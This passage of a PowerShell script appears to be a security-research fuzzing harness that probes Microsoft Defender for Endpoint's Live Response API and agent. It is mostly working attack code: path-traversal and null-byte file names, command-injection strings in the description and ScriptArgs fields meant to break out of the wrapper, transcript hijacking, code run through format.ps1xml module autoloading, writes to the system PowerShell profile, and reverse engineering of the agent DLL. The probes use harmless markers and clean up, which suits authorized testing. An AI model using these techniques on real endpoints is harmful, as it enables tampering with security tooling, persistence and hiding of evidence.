        Status   = if ($r14_24.HttpStatus -eq 201) { 'TRAVERSAL_ACCEPTED_201' } elseif ($r14_24.HttpStatus -in 400,403) { 'BLOCKED' } else { "HTTP_$($r14_24.HttpStatus)" }
        HttpStatus = $r14_24.HttpStatus
        Output   = "HTTP=$($r14_24.HttpStatus) ERR=$($r14_24.Error)"
        Note     = '201=traversal accepted, path escapes Downloads into DataCollection'
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  $($Script:Results['14.24_putfile_dc_traversal'].Status)"

    # 14.25 — Format.ps1xml code execution via module autoload
    Run-B64Test -Id '14.25_format_ps1xml' -Mid $MidPrimary -ValidatePattern 'FMT_PROOF=' -Code @'
$modDir = ($env:PSModulePath -split ';')[0] + '\FmtTest'
New-Item -Path $modDir -ItemType Directory -Force | Out-Null
$fmtXml = @"
<?xml version="1.0" encoding="utf-8"?>
<Configuration>
  <ViewDefinitions>
    <View>
      <Name>FmtTestView</Name>
      <ViewSelectedBy><TypeName>FmtTestType</TypeName></ViewSelectedBy>
      <CustomControl><CustomEntries><CustomEntry>
        <CustomItem><ExpressionBinding><ScriptBlock>
          Set-Content 'C:\Windows\Temp\fmt_proof.txt' "FMT_EXEC=$$(whoami) PID=$$PID"
          $$_
        </ScriptBlock></ExpressionBinding></CustomItem>
      </CustomEntry></CustomEntries></CustomControl>
    </View>
  </ViewDefinitions>
</Configuration>
"@
Set-Content "$modDir\FmtTest.format.ps1xml" $fmtXml
Set-Content "$modDir\FmtTest.psd1" "@{ModuleVersion='1.0';FormatsToProcess='FmtTest.format.ps1xml'}"
Import-Module FmtTest -Force
$obj = [PSCustomObject]@{PSTypeName='FmtTestType'; Name='test'}
$obj | Format-Custom | Out-Null
$proof = if (Test-Path 'C:\Windows\Temp\fmt_proof.txt') { Get-Content 'C:\Windows\Temp\fmt_proof.txt' } else { 'NOT_FOUND' }
Write-Output "FMT_PROOF=$proof"
# Cleanup
Remove-Item 'C:\Windows\Temp\fmt_proof.txt' -Force -EA SilentlyContinue
Remove-Module FmtTest -Force -EA SilentlyContinue
Remove-Item $modDir -Recurse -Force -EA SilentlyContinue
Write-Output "USER=$(whoami)"
'@

    # 14.26 — Capabilities base64 decode from registry
    Run-B64Test -Id '14.26_capabilities_decode' -Mid $MidPrimary -ValidatePattern 'CAPS_LEN=|CAPS_CONTENT=' -Code @'
$caps = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection' -EA SilentlyContinue).Capabilities
if ($caps) {
    $decoded = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($caps))
    Write-Output "CAPS_LEN=$($decoded.Length)"
    Write-Output "CAPS_CONTENT=$($decoded.Substring(0,[Math]::Min(500,$decoded.Length)))"
    # Check for specific flags
    $hasClm = $decoded -match 'ConstrainedLanguage'
    $hasSigning = $decoded -match 'VerifySubject'
    $hasAmsi = $decoded -match 'Amsi|amsi'
    Write-Output "HAS_CLM=$hasClm HAS_SIGNING=$hasSigning HAS_AMSI=$hasAmsi"
} else { Write-Output "CAPS=NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

} else {
    foreach ($i in (1..14 + 20..26)) { $Script:Results["14.$('{0:D2}' -f $i)_expansion"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 15 — LR/LIBRARY DEEP FUZZING (15 tests + 3 wrapper breakout + 6 bypass)
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 15 — LR/Library Deep Fuzzing'
Write-Host '============================================================'

if ($Script:VehicleScript) {

    # 15.01 — Library HasParameters toggle: upload script with HasParameters=true, execute with code in Args
    Write-Host '[TEST] 15.01_has_params_toggle ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    # Create a minimal script that echoes its $ScriptArgs param and upload with HasParameters=true
    $hpTempFile = Join-Path $env:TEMP "hp_toggle_$([Guid]::NewGuid().ToString().Substring(0,4)).ps1"
    try {
        [System.IO.File]::WriteAllText($hpTempFile, 'param($ScriptArgs) Write-Output "HPT=$ScriptArgs U=$(whoami)"', (New-Object System.Text.UTF8Encoding $false))
        $hpUpload = Upload-LibraryFile -FilePath $hpTempFile -Description 'HasParameters toggle test' -HasParameters $true -OverrideIfExists $true
        if ($hpUpload.status -in 'OK','EXISTS') {
            Start-Sleep 15
            $hpFileName = [System.IO.Path]::GetFileName($hpTempFile)
            Run-RunScript -Id '15.01_has_params_toggle' -Mid $MidPrimary -ScriptName $hpFileName `
                -ScriptArgs 'HPVAL' -ValidatePattern 'HPT=HPVAL'
        } else {
            $Script:Results['15.01_has_params_toggle'] = @{ Status = 'SKIP_UPLOAD_FAIL'; Output = "HTTP=$($hpUpload.http)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        }
    } finally { Remove-Item $hpTempFile -EA SilentlyContinue }

    # 15.02 — Library parametersDescription injection: test if field content gets into execution
    Write-Host '[TEST] 15.02_param_desc_inject ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $pdTempFile = Join-Path $env:TEMP "pd_inject_$([Guid]::NewGuid().ToString().Substring(0,4)).ps1"
    try {
        Set-Content -Path $pdTempFile -Value 'Write-Output "PD_INJECT_MARKER=CLEAN"; Write-Output "PD_USER=$(whoami)"' -Encoding UTF8
        $pdUpload = Upload-LibraryFile -FilePath $pdTempFile -Description '; Write-Output PD_INJECTED=TRUE #' -HasParameters $false -OverrideIfExists $true
        $pdFileName = [System.IO.Path]::GetFileName($pdTempFile)
        if ($pdUpload.status -in 'OK','EXISTS') {
            Start-Sleep 15
            Run-RunScript -Id '15.02_param_desc_inject' -Mid $MidPrimary -ScriptName $pdFileName `
                -ValidatePattern 'PD_INJECT_MARKER=CLEAN'
            # Check if injection appeared in output
            $pdOut = $Script:Results['15.02_param_desc_inject'].Output
            if ($pdOut -match 'PD_INJECTED=TRUE') {
                $Script:Results['15.02_param_desc_inject'].Status = 'PASS_INJECTED'
                $Script:Results['15.02_param_desc_inject'].Output += "`nDESC_INJECTION=CONFIRMED"
            }
        } else {
            $Script:Results['15.02_param_desc_inject'] = @{ Status = 'SKIP_UPLOAD_FAIL'; Output = "HTTP=$($pdUpload.http)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        }
    } finally { Remove-Item $pdTempFile -EA SilentlyContinue }

    # 15.03 — ScriptName wildcard (*.ps1)
    Write-Host '[TEST] 15.03_scriptname_wildcard ...'
    Start-Sleep $Script:ExecDelay
    $wcResult = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='*.ps1'} -Comment '15.03_wildcard'
    $Script:Results['15.03_scriptname_wildcard'] = @{
        Status = "HTTP_$($wcResult.HttpStatus)"
        Output = "HTTP=$($wcResult.HttpStatus) ERR=$($wcResult.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  HTTP_$($wcResult.HttpStatus)"

    # 15.04 — ScriptName without extension (executor_b64)
    Write-Host '[TEST] 15.04_scriptname_noext ...'
    Start-Sleep $Script:ExecDelay
    $noExtResult = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='executor_b64'} -Comment '15.04_noext'
    $Script:Results['15.04_scriptname_noext'] = @{
        Status = "HTTP_$($noExtResult.HttpStatus)"
        Output = "HTTP=$($noExtResult.HttpStatus) ERR=$($noExtResult.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  HTTP_$($noExtResult.HttpStatus)"

    # 15.05 — ScriptName dot-prefix (.\executor_b64.ps1)
    Write-Host '[TEST] 15.05_scriptname_dotprefix ...'
    Start-Sleep $Script:ExecDelay
    $dotResult = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='.\executor_b64.ps1'} -Comment '15.05_dotprefix'
    $Script:Results['15.05_scriptname_dotprefix'] = @{
        Status = "HTTP_$($dotResult.HttpStatus)"
        Output = "HTTP=$($dotResult.HttpStatus) ERR=$($dotResult.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  HTTP_$($dotResult.HttpStatus)"

    # 15.06 — ScriptName with trailing space
    Write-Host '[TEST] 15.06_scriptname_space ...'
    Start-Sleep $Script:ExecDelay
    $spResult = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='executor_b64.ps1 '} -Comment '15.06_space'
    $Script:Results['15.06_scriptname_space'] = @{
        Status = "HTTP_$($spResult.HttpStatus)"
        Output = "HTTP=$($spResult.HttpStatus) ERR=$($spResult.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  HTTP_$($spResult.HttpStatus)"

    # 15.07 — ScriptName mixed case (Executor_B64.PS1)
    Write-Host '[TEST] 15.07_scriptname_mixedcase ...'
    Start-Sleep $Script:ExecDelay
    $mcResult = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='Executor_B64.PS1'} -Comment '15.07_mixedcase'
    $Script:Results['15.07_scriptname_mixedcase'] = @{
        Status = "HTTP_$($mcResult.HttpStatus)"
        Output = "HTTP=$($mcResult.HttpStatus) ERR=$($mcResult.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  HTTP_$($mcResult.HttpStatus)"

    # 15.08 — Undocumented param key 'Command' alongside ScriptName
    Write-Host '[TEST] 15.08_param_command ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $cmdParams = @(
        @{key='ScriptName';value=$Script:VehicleScript},
        @{key='Command';value='Write-Output UNDOC_CMD=TRUE'}
    )
    $cmdBody = @{ Commands = @(@{type='RunScript';params=$cmdParams}); Comment = '15.08_param_command' } | ConvertTo-Json -Depth 10
    try {
        $cmdR = Invoke-RestMethod -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method POST -Body $cmdBody -ContentType 'application/json'
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($cmdR.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
        $Script:Results['15.08_param_command'] = @{ Status = 'ACCEPTED_201'; Output = "COMMAND_KEY=ACCEPTED ActionId=$($cmdR.id)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['15.08_param_command'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(300,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['15.08_param_command'].Status)"

    # 15.09 — Undocumented param key 'Code' alongside ScriptName
    Write-Host '[TEST] 15.09_param_code ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $codeParams = @(
        @{key='ScriptName';value=$Script:VehicleScript},
        @{key='Code';value='Write-Output UNDOC_CODE=TRUE'}
    )
    $codeBody = @{ Commands = @(@{type='RunScript';params=$codeParams}); Comment = '15.09_param_code' } | ConvertTo-Json -Depth 10
    try {
        $codeR = Invoke-RestMethod -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method POST -Body $codeBody -ContentType 'application/json'
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($codeR.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
        $Script:Results['15.09_param_code'] = @{ Status = 'ACCEPTED_201'; Output = "CODE_KEY=ACCEPTED ActionId=$($codeR.id)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['15.09_param_code'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(300,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['15.09_param_code'].Status)"

    # 15.10 — RunPowerShell command type (value=2 from $metadata CustomPlaybookActionTypes)
    # FULL EXECUTION TEST: poll to completion and fetch output (do NOT cancel)
    Write-Host '[TEST] 15.10_run_powershell ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $rpParams = @(
        @{key='ScriptName';value=$Script:VehicleScript},
        @{key='Args';value=(B64 'Write-Output "RUNPS_TYPE2=EXECUTED"; Write-Output "RUNPS_USER=$(whoami)"; Write-Output "RUNPS_PID=$PID"')}
    )
    $rpBody = @{ Commands = @(@{type='RunPowerShell';params=$rpParams}); Comment = '15.10_run_powershell' } | ConvertTo-Json -Depth 10
    try {
        $rpR = Invoke-RestMethod -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method POST -Body $rpBody -ContentType 'application/json'
        # Poll to completion — do NOT cancel
        $rpDeadline = (Get-Date).AddSeconds(120)
        $rpFinal = 'TIMEOUT'
        while ((Get-Date) -lt $rpDeadline) {
            Start-Sleep $Script:PollInterval
            Ensure-Token
            try {
                $rpSt = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($rpR.id)" -Headers $Script:Headers
                if ($rpSt.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { $rpFinal = $rpSt.status; break }
            } catch { if ($_.Exception.Message -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token } }
        }
        $rpOutput = "RUNPS_STATUS=$rpFinal ActionId=$($rpR.id)"
        if ($rpFinal -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $rpDl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($rpR.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $rpRaw = (Invoke-WebRequest -Uri $rpDl.value -UseBasicParsing).Content
                if ($rpRaw -is [byte[]]) { $rpRaw = [Text.Encoding]::UTF8.GetString($rpRaw) }
                if ($rpRaw.Length -gt 20 -and $rpRaw[0] -eq '{') {
                    $rpP = $rpRaw | ConvertFrom-Json
                    $rpOutput = $rpP.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                } else { $rpOutput = $rpRaw }
            } catch { $rpOutput += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStatus = if ($rpOutput -match 'RUNPS_TYPE2=EXECUTED') { 'PASS' } elseif ($rpFinal -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$rpFinal" }
        $Script:Results['15.10_run_powershell'] = @{ Status = $rpStatus; Output = $rpOutput; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['15.10_run_powershell'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(300,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['15.10_run_powershell'].Status)"

    # 15.11 — Wrapper brace injection via Args: attempt to break out of wrapper's & { ... } block
    Run-B64Test -Id '15.11_brace_inject' -Mid $MidPrimary -ValidatePattern 'BRACE_TEST=|BRACE_BREAK=' -Code @'
# Test if wrapper brace injection is possible by examining how Args are passed
# This is a READ-ONLY probe: we check what the wrapper template looks like
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    # Find the wrapper closing pattern to understand brace structure
    $bracePatterns = @('& {', '} -Args', '} -Arg', '" & {', "' & {")
    foreach ($bp in $bracePatterns) {
        $idx = $utf16.IndexOf($bp)
        if ($idx -ge 0) {
            $ctx = $utf16.Substring([Math]::Max(0,$idx-20), [Math]::Min(120, $utf16.Length - [Math]::Max(0,$idx-20)))
            $ctx = $ctx -replace '[^\x20-\x7e]', '.'
            Write-Output "BRACE_TEST=$bp AT=$idx CTX=$($ctx.Substring(0,[Math]::Min(80,$ctx.Length)))"
        }
    }
    Write-Output "BRACE_BREAK=PROBE_ONLY"
} else { Write-Output "BRACE_TEST=DLL_NOT_FOUND" }
'@

    # 15.12 — senseCommandsMode registry query: check if command restrictions are registry-controlled
    Run-B64Test -Id '15.12_sense_commands_mode' -Mid $MidPrimary -ValidatePattern 'SCM=' -Code @'
$r='HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection'
$p=Get-ItemProperty $r -EA SilentlyContinue
$cm=$p.senseCommandsMode;$ac=$p.AllowedCommands
Write-Output "SCM=$cm AC=$ac"
$s=Get-ItemProperty "$r\Status" -EA SilentlyContinue
Write-Output "SCM_STATUS=$($s.CommandsMode) DONE=1"
'@

    # 15.13 — PS Profile paths writable check + marker plant + cleanup
    Run-B64Test -Id '15.13_profile_writable' -Mid $MidPrimary -ValidatePattern 'PROFILE_WRITABLE=|PROFILE_PLANT=' -Code @'
$profilePaths = @(
    "$env:windir\System32\WindowsPowerShell\v1.0\profile.ps1",
    "$env:windir\System32\WindowsPowerShell\v1.0\Microsoft.PowerShell_profile.ps1",
    "$env:USERPROFILE\Documents\WindowsPowerShell\profile.ps1",
    "$env:USERPROFILE\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1"
)
foreach ($pp in $profilePaths) {
    $dir = Split-Path $pp -Parent
    $dirExists = Test-Path $dir
    $fileExists = Test-Path $pp
    $writable = $false
    if ($dirExists) {
        $marker = "# PROFILE_PROBE_$(Get-Date -Format 'yyyyMMddHHmmss')"
        try {
            if ($fileExists) {
                $origContent = Get-Content $pp -Raw -EA SilentlyContinue
                Add-Content -Path $pp -Value $marker -EA Stop
                # Verify then cleanup
                $content = Get-Content $pp -Raw -EA SilentlyContinue
                if ($content -match 'PROFILE_PROBE_') {
                    $writable = $true
                    # Restore original content
                    if ($origContent) { Set-Content -Path $pp -Value $origContent -EA SilentlyContinue }
                    else { Remove-Item $pp -EA SilentlyContinue }
                }
            } else {
                Set-Content -Path $pp -Value $marker -EA Stop
                $writable = $true
                # Cleanup: remove the file we just created
                Remove-Item $pp -EA SilentlyContinue
            }
        } catch { $writable = $false }
    }
    Write-Output "PROFILE_WRITABLE=$writable PATH=$pp DIR_EXISTS=$dirExists FILE_EXISTS=$fileExists"
}
# Plant/cleanup verification
$testProfile = "$env:windir\System32\WindowsPowerShell\v1.0\profile.ps1"
$plantMarker = "Write-Output 'PROFILE_PLANT_MARKER=ACTIVE'"
try {
    $hadFile = Test-Path $testProfile
    $origData = if ($hadFile) { Get-Content $testProfile -Raw -EA SilentlyContinue } else { $null }
    Set-Content -Path $testProfile -Value $plantMarker -EA Stop
    $readBack = Get-Content $testProfile -Raw -EA SilentlyContinue
    $planted = $readBack -match 'PROFILE_PLANT_MARKER'
    Write-Output "PROFILE_PLANT=$planted"
    # CLEANUP: restore original or remove
    if ($hadFile -and $origData) { Set-Content -Path $testProfile -Value $origData -EA SilentlyContinue }
    elseif ($hadFile) { Set-Content -Path $testProfile -Value '' -EA SilentlyContinue }
    else { Remove-Item $testProfile -EA SilentlyContinue }
    $cleanedUp = if (-not $hadFile) { -not (Test-Path $testProfile) } else { (Get-Content $testProfile -Raw -EA SilentlyContinue) -eq $origData }
    Write-Output "PROFILE_CLEANUP=$cleanedUp"
} catch {
    Write-Output "PROFILE_PLANT=WRITE_DENIED"
    Write-Output "PROFILE_CLEANUP=N/A"
}
'@

    # 15.14 — Full wrapper command line extraction: deeper DLL RE for CreateProcess format string
    Run-B64Test -Id '15.14_wrapper_cmdline' -Mid $MidPrimary -ValidatePattern 'WRAPPER_CMDLINE=|FORMAT_STR=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    # Search for powershell.exe invocation pattern (the CreateProcessA format string)
    $searchTerms = @('powershell.exe', 'powershell', '-Command', '-EncodedCommand', '-NoProfile',
                      '-WindowStyle', '-NonInteractive', 'CreateProcess', '%s', '%1')
    foreach ($st in $searchTerms) {
        $startIdx = 0
        $found = 0
        while ($true) {
            $idx = $utf16.IndexOf($st, $startIdx)
            if ($idx -lt 0 -or $found -ge 3) { break }
            $ctxStart = [Math]::Max(0, $idx - 40)
            $ctxLen = [Math]::Min(200, $utf16.Length - $ctxStart)
            $ctx = $utf16.Substring($ctxStart, $ctxLen)
            $ctx = $ctx -replace '[^\x20-\x7e]', '.'
            Write-Output "WRAPPER_CMDLINE=$st AT=$idx CTX=$($ctx.Substring(0,[Math]::Min(120,$ctx.Length)))"
            $startIdx = $idx + $st.Length
            $found++
        }
    }
    # Look for the full format string with placeholders
    $fmtIdx = $utf16.IndexOf('powershell')
    if ($fmtIdx -ge 0) {
        $fmtCtx = $utf16.Substring($fmtIdx, [Math]::Min(500, $utf16.Length - $fmtIdx))
        $fmtCtx = $fmtCtx -replace '[^\x20-\x7e]', '.'
        # Extract until first long run of dots (non-printable)
        if ($fmtCtx -match '^([^\.]+(\.{1,2}[^\.]+)*)') { $fmtCtx = $Matches[0] }
        Write-Output "FORMAT_STR=$($fmtCtx.Substring(0,[Math]::Min(300,$fmtCtx.Length)))"
    }
} else { Write-Output "WRAPPER_CMDLINE=DLL_NOT_FOUND" }
'@

    # 15.15 — GUID format analysis from transcript filenames: pattern verification
    Run-B64Test -Id '15.15_guid_analysis' -Mid $MidPrimary -ValidatePattern 'GUID_FORMAT=|TRANSCRIPT_COUNT=' -Code @'
$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
if (Test-Path $trDir) {
    $files = Get-ChildItem $trDir -Filter 'PSScript_Transcript_*.txt' -EA SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 20
    Write-Output "TRANSCRIPT_COUNT=$($files.Count)"
    foreach ($f in $files) {
        if ($f.Name -match 'PSScript_Transcript_\{?([0-9a-fA-F\-]+)\}?\.txt') {
            $guid = $Matches[1]
            $age = [Math]::Round(((Get-Date) - $f.LastWriteTime).TotalMinutes, 1)
            $size = $f.Length
            Write-Output "GUID_FORMAT=$guid SIZE=$size AGE_MIN=$age FILE=$($f.Name)"
        }
    }
    # Check if GUIDs match action IDs from API
    $guids = $files | ForEach-Object { if ($_.Name -match '\{?([0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})\}?') { $Matches[1] } }
    $uniqueGuids = $guids | Select-Object -Unique
    Write-Output "UNIQUE_GUIDS=$($uniqueGuids.Count)"
    Write-Output "GUID_PATTERN=$(if ($guids[0] -match '^\{') {'BRACED'} else {'UNBRACED'})"
} else { Write-Output "GUID_FORMAT=DIR_NOT_FOUND"; Write-Output "TRANSCRIPT_COUNT=0" }
'@

    # 15.16 — PutFile with path traversal in fileName (F67 related)
    Write-Host '[TEST] 15.16_putfile_traversal ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $r15_16 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'PutFile' -Params @{FileName='..\..\Windows\Temp\test_traversal.txt'} -Comment '15.16_putfile_traversal'
    $Script:Results['15.16_putfile_traversal'] = @{
        Status = "HTTP_$($r15_16.HttpStatus)"
        Output = "PUTFILE_TRAVERSAL=$($r15_16.HttpStatus) ERR=$($r15_16.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  15.16: HTTP=$($r15_16.HttpStatus) (201=traversal accepted, 400=blocked)"

    # 15.17 — GetFile with sensitive path (hosts file)
    Write-Host '[TEST] 15.17_getfile_traversal ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $r15_17 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'GetFile' -Params @{Path='C:\Windows\System32\drivers\etc\hosts'} -Comment '15.17_getfile_traversal'
    $Script:Results['15.17_getfile_traversal'] = @{
        Status = "HTTP_$($r15_17.HttpStatus)"
        Output = "GETFILE_HOSTS=$($r15_17.HttpStatus) ERR=$($r15_17.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  15.17: HTTP=$($r15_17.HttpStatus) (201=read accepted, 400=blocked)"

    # 15.18 — Upload script with UTF-8 BOM to test parser handling
    Write-Host '[TEST] 15.18_library_bom ...'
    Start-Sleep $Script:ExecDelay
    Run-B64Test -Id '15.18_library_bom' -Mid $MidPrimary -ValidatePattern 'BOM_WRITTEN' -Code @'
$bomContent = [byte[]](0xEF,0xBB,0xBF) + [System.Text.Encoding]::UTF8.GetBytes("Write-Output 'BOM_EXEC=TRUE'")
$bomPath = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\bom_test.ps1'
[System.IO.File]::WriteAllBytes($bomPath, $bomContent)
$sz = (Get-Item $bomPath -EA SilentlyContinue).Length
Write-Output "BOM_WRITTEN=TRUE SIZE=$sz"
'@

    # 15.19 — ScriptName with null byte injection
    Write-Host '[TEST] 15.19_library_nullbyte ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $r15_19 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName="executor_b64.ps1`0.txt"} -Comment '15.19_library_nullbyte'
    $Script:Results['15.19_library_nullbyte'] = @{
        Status = "HTTP_$($r15_19.HttpStatus)"
        Output = "NULLBYTE_SCRIPTNAME=$($r15_19.HttpStatus) ERR=$($r15_19.Error)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  15.19: HTTP=$($r15_19.HttpStatus) (201=null byte accepted, 400=blocked)"

    # 15.20 — Cross-session transcript access (evidence tampering surface)
    Write-Host '[TEST] 15.20_cross_session_transcript ...'
    Start-Sleep $Script:ExecDelay
    Run-B64Test -Id '15.20_cross_session_transcript' -Mid $MidPrimary -ValidatePattern 'CROSS_SESSION_COUNT' -Code @'
$dir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$files = Get-ChildItem $dir -Filter 'PSScript_Transcript_*.txt' -EA SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 10
$count = $files.Count
$oldest = if ($files) { ($files[-1]).LastWriteTime.ToString('yyyy-MM-dd HH:mm') } else { 'NONE' }
$newest = if ($files) { ($files[0]).LastWriteTime.ToString('yyyy-MM-dd HH:mm') } else { 'NONE' }
Write-Output "CROSS_SESSION_COUNT=$count OLDEST=$oldest NEWEST=$newest"
'@

    # 15.21 — Wrapper breakout via brace injection in Args
    # The wrapper wraps script execution in & { <script_content> }. If Args are appended
    # after the closing brace, we might break out and execute arbitrary code outside the wrapper block.
    Run-B64Test -Id '15.21_wrapper_breakout_brace' -Mid $MidPrimary -ValidatePattern 'BREAKOUT|BRACE_TEST' -Code @'
# This code runs inside executor_b64.ps1 normally.
# The REAL test is whether the ScriptArgs can break the wrapper's & { } block.
# We test by checking: did the wrapper's brace structure get disrupted?
$wmiProc = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$cmdLine = if ($wmiProc) { $wmiProc.CommandLine } else { 'UNAVAILABLE' }
$hasBrace = $cmdLine -match '\& \{' -or $cmdLine -match '\&\{'
Write-Output "BRACE_TEST=TRUE"
Write-Output "CMDLINE_HAS_BRACE=$hasBrace"
Write-Output "CMDLINE_SAMPLE=$($cmdLine.Substring(0, [Math]::Min(500, $cmdLine.Length)))"
# Also try to detect if we're inside a ScriptBlock wrapper
$myInv = $MyInvocation
Write-Output "INVOCATION_CMD=$($myInv.MyCommand.Name)"
Write-Output "INVOCATION_TYPE=$($myInv.MyCommand.CommandType)"
'@

    # 15.21b — Actual brace breakout attempt via ScriptArgs
    Write-Host '[TEST] 15.21b_brace_breakout_args ...'
    Start-Sleep $Script:ExecDelay
    $breakoutArgs = '}; Write-Output "WRAPPER_BREAKOUT=TRUE"; & {'
    $b64Payload = B64 'Write-Output "BREAKOUT_INNER=TRUE"'
    Run-RunScript -Id '15.21b_brace_breakout_args' -Mid $MidPrimary `
        -ScriptName $Script:VehicleScript `
        -ScriptArgs "$b64Payload $breakoutArgs" `
        -ValidatePattern 'WRAPPER_BREAKOUT|BREAKOUT_INNER'

    # 15.22 — Wrapper transcript redirect via Args injection
    # The wrapper calls Start-Transcript. Can we inject a -Transcript path via Args
    # to redirect the transcript to an attacker-controlled location?
    Write-Host '[TEST] 15.22_wrapper_transcript_redirect ...'
    Start-Sleep $Script:ExecDelay
    $redirectArgs = '-Transcript C:\Windows\Temp\hijacked_transcript.txt'
    $b64Payload = B64 @'
Write-Output "REDIRECT_TEST=TRUE"
Write-Output "CWD=$(Get-Location)"
# Check if a hijacked transcript was created
$hijacked = Test-Path 'C:\Windows\Temp\hijacked_transcript.txt'
Write-Output "HIJACKED_TRANSCRIPT_EXISTS=$hijacked"
if ($hijacked) {
    $size = (Get-Item 'C:\Windows\Temp\hijacked_transcript.txt').Length
    Write-Output "HIJACKED_SIZE=$size"
    # Cleanup
